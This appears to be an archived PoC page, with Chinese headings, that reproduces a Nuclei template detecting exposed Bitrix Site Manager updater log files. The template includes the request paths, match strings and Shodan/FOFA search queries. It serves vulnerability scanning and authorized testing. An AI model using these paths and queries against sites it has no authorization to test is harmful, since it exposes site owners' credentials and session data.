---
title: 'bitrix-log-file-disclosure: Bitrix Site Manager - Log File Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: bitrix-log-file-disclosure
published: '2025-12-12'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/bitrix-log-file-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/fVyP0J_JXtnh2J7W1DUXaHN-TFWWWCGMtECP7M4bi9DUo_2FzILr6JcAelOoagesy1jYwCcHfhq13VTwKJiK6CcdoG0Gv2LL-Skd3OJ0CKKZVA
references:
- https://pentest-tools.com/vulnerabilities-exploits/bitrix-site-manager-log-file-disclosure_28274
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/exposures/logs/bitrix-log-file-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/bitrix-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/bitrix-path-disclosure_28439
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-B8zS65mA
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://github.com/projectdiscovery/nuclei-templates/releases
---

# bitrix-log-file-disclosure: Bitrix Site Manager - Log File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fVyP0J_JXtnh2J7W1DUXaHN-TFWWWCGMtECP7M4bi9DUo_2FzILr6JcAelOoagesy1jYwCcHfhq13VTwKJiK6CcdoG0Gv2LL-Skd3OJ0CKKZVA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：bitrix-log-file-disclosure
- **收录日期**：2025-12-12
- **PoC 状态**：Public

## 描述

Detected Bitrix Site Manager log files, potentially exposing sensitive information including database credentials, file paths, SQL queries, and user session data.

## PoC

```yaml
id: bitrix-log-file-disclosure

info:
  name: Bitrix Site Manager - Log File Disclosure
  author: 0x_Akoko
  severity: medium
  description: |
    Detected Bitrix Site Manager log files, potentially exposing sensitive information including database credentials, file paths, SQL queries, and user session data.
  reference:
    - https://dev.1c-bitrix.ru/learning/course/index.php?COURSE_ID=43&LESSON_ID=2795
    - https://dev.1c-bitrix.ru/api_help/main/general/error.php
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-532
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.html:"bitrix"
    fofa-query: body="/bitrix/modules/"
  tags: exposure,bitrix,logs,files,disclosure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/bitrix/modules/updater.log"
      - "{{BaseURL}}/bitrix/modules/updater_partner.log"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "LICENSE_KEY"
          - "CUpdateClient"
          - "UPD_SUCCESS"
          - "UPD_ERROR"
          - "SUPD_VER"
          - "bitm_"
        condition: or

      - type: word
        part: content_type
        words:
          - "text/plain"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502203dfb2b76dcbdb3838144f2b16e30edcaed78545ec450dbf5387a5692a101b6b00221009b19afa63f2c6029df29549506e4b00d385d57768949bc0d26aa90429ffeb182:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bitrix-log-file-disclosure-bitrix-site-manager-log-file-disclosure.yaml`](../../pocs/2025/2025_bitrix-log-file-disclosure-bitrix-site-manager-log-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/bitrix-log-file-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/bitrix-site-manager-log-file-disclosure_28274
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/exposures/logs/bitrix-log-file-disclosure.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/bitrix-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/bitrix-path-disclosure_28439
- https://changes.detectify.com/en/now-testing-for-the-following-vulnerabilities-B8zS65mA
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://github.com/projectdiscovery/nuclei-templates/releases
